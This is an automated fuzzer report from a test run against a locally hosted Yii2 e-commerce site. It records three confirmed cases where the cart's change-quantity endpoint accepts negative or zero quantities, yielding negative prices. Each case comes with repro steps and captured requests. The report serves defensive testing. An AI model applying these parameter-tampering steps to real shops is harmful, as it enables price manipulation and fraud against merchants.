# Fuzzer report — thecodeholic-yii2-ecommerce-website

- Run id: `20261202-233855`
- LLM: **enabled**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| logic_param | 3 |
| **total** | 3 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| logic_param | `POST http://localhost:9067/cart/change-quantity` | `quantity` | `-1` | invariant |
| logic_param | `POST http://localhost:9067/cart/change-quantity` | `quantity` | `0` | invariant |
| logic_param | `POST http://localhost:9067/cart/change-quantity` | `quantity` | `-999999` | invariant |

## Confirmed findings (with evidence)

### logic_param — logic-1
- oracle: `invariant`
- endpoint: `POST http://localhost:9067/cart/change-quantity`
- candidate parameter/field: `quantity` = `-1`
- detail: invariant 'quantity >= 1' broken: server accepted quantity=-1 and completed the flow
- repro:
  1. POST /cart/add
  2. POST /cart/change-quantity
  3. GET /cart/index
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9067/cart/change-quantity', 'identity': 'attacker', 'body': {'id': 1, 'quantity': -1}}
  mutating_response: {'status': 200, 'size': 35, 'body': {'quantity': '-1', 'price': '-$29.99'}}
  final_response: {'status': 200, 'size': 3753, 'body': '<!DOCTYPE html>\n<html lang="en-US">\n<head>\n    <meta charset="UTF-8">\n    <meta http-equiv="X-UA-Compatible" content="IE=edge">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n        <title></title>\n    <meta name="csrf-param" content="_csrf-frontend">\n<meta name="csrf-token" content="w0vMugQji6VhBcoo-ba4dzXEF0l8sd5aUqj2pZp3-…
  ```

### logic_param — logic-2
- oracle: `invariant`
- endpoint: `POST http://localhost:9067/cart/change-quantity`
- candidate parameter/field: `quantity` = `0`
- detail: invariant 'quantity >= 1' broken: server accepted quantity=0 and completed the flow
- repro:
  1. POST /cart/add
  2. POST /cart/change-quantity
  3. GET /cart/index
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9067/cart/change-quantity', 'identity': 'attacker', 'body': {'id': 1, 'quantity': 0}}
  mutating_response: {'status': 200, 'size': 32, 'body': {'quantity': '0', 'price': '$0.00'}}
  final_response: {'status': 200, 'size': 3749, 'body': '<!DOCTYPE html>\n<html lang="en-US">\n<head>\n    <meta charset="UTF-8">\n    <meta http-equiv="X-UA-Compatible" content="IE=edge">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n        <title></title>\n    <meta name="csrf-param" content="_csrf-frontend">\n<meta name="csrf-token" content="Ckjlu6oL5FbBdSwuHbCru92a04rAzGIaV54hLfc7f…
  ```

### logic_param — logic-3
- oracle: `invariant`
- endpoint: `POST http://localhost:9067/cart/change-quantity`
- candidate parameter/field: `quantity` = `-999999`
- detail: invariant 'quantity >= 1' broken: server accepted quantity=-999999 and completed the flow
- repro:
  1. POST /cart/add
  2. POST /cart/change-quantity
  3. GET /cart/index
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9067/cart/change-quantity', 'identity': 'attacker', 'body': {'id': 1, 'quantity': -999999}}
  mutating_response: {'status': 200, 'size': 48, 'body': {'quantity': '-999999', 'price': '-$29,989,970.01'}}
  final_response: {'status': 200, 'size': 3771, 'body': '<!DOCTYPE html>\n<html lang="en-US">\n<head>\n    <meta charset="UTF-8">\n    <meta http-equiv="X-UA-Compatible" content="IE=edge">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n        <title></title>\n    <meta name="csrf-param" content="_csrf-frontend">\n<meta name="csrf-token" content="R54P982xkNfHXvIqgVDphBkeZ3fO-hnxYHXvCP84U…
  ```
